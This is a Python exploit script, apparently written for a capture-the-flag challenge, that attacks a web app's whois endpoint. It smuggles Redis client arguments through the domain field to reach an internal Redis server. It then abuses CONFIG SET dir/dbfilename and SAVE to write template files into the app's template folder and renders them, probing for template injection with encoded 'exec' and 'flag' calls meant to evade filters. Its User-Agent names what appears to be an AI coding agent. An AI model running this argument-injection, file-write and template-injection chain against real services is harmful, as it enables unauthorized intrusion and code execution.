#!/usr/bin/env python3
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "template_funcs"
OUT.mkdir(exist_ok=True)

def api(domain):
    req = urllib.request.Request(
        BASE + "/api/whois",
        data=urllib.parse.urlencode({"domain": domain}).encode(),
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-template-funcs"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

def redis(cmd):
    return api(f"-h 127.0.0.1 -p 6379 {cmd}")

def render(name):
    try:
        with urllib.request.urlopen(BASE + "/render?" + urllib.parse.urlencode({"tpl": name}), timeout=10) as r:
            return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")
    except Exception as e:
        return "EXC", repr(e)

payloads = [
    ("plain", "PLAINOK"),
    ("num", "{{7}}"),
    ("bad", "{{nosuchfunc}}"),
    ("envfn", "{{env}}"),
    ("printfn", "{{printf}}"),
    ("printfx", "{{printf `%s` `X`}}"),
    ("execfn", "{{ex%65c}}"),
    ("flagfn", "{{fl%61g}}"),
]

log = []
redis("CONFIG SET dir /app/tpl")
for name, payload in payloads:
    log.append(f"### case {name} payload {payload}\n")
    for cmd in [
        "FLUSHDB",
        f"CONFIG SET dbfilename {name}.tpl",
        f"SET {name} {payload}",
        "SAVE",
    ]:
        st, out = redis(cmd)
        log.append(f"{cmd} => {st} {out[:300]}\n")
    st, body = render(name)
    (OUT / f"{name}.body").write_text(body, errors="replace")
    log.append(f"render => {st}\n{body[:1500]}\n")

(OUT / "summary.txt").write_text("\n".join(log), errors="replace")
print((OUT / "summary.txt").read_text())
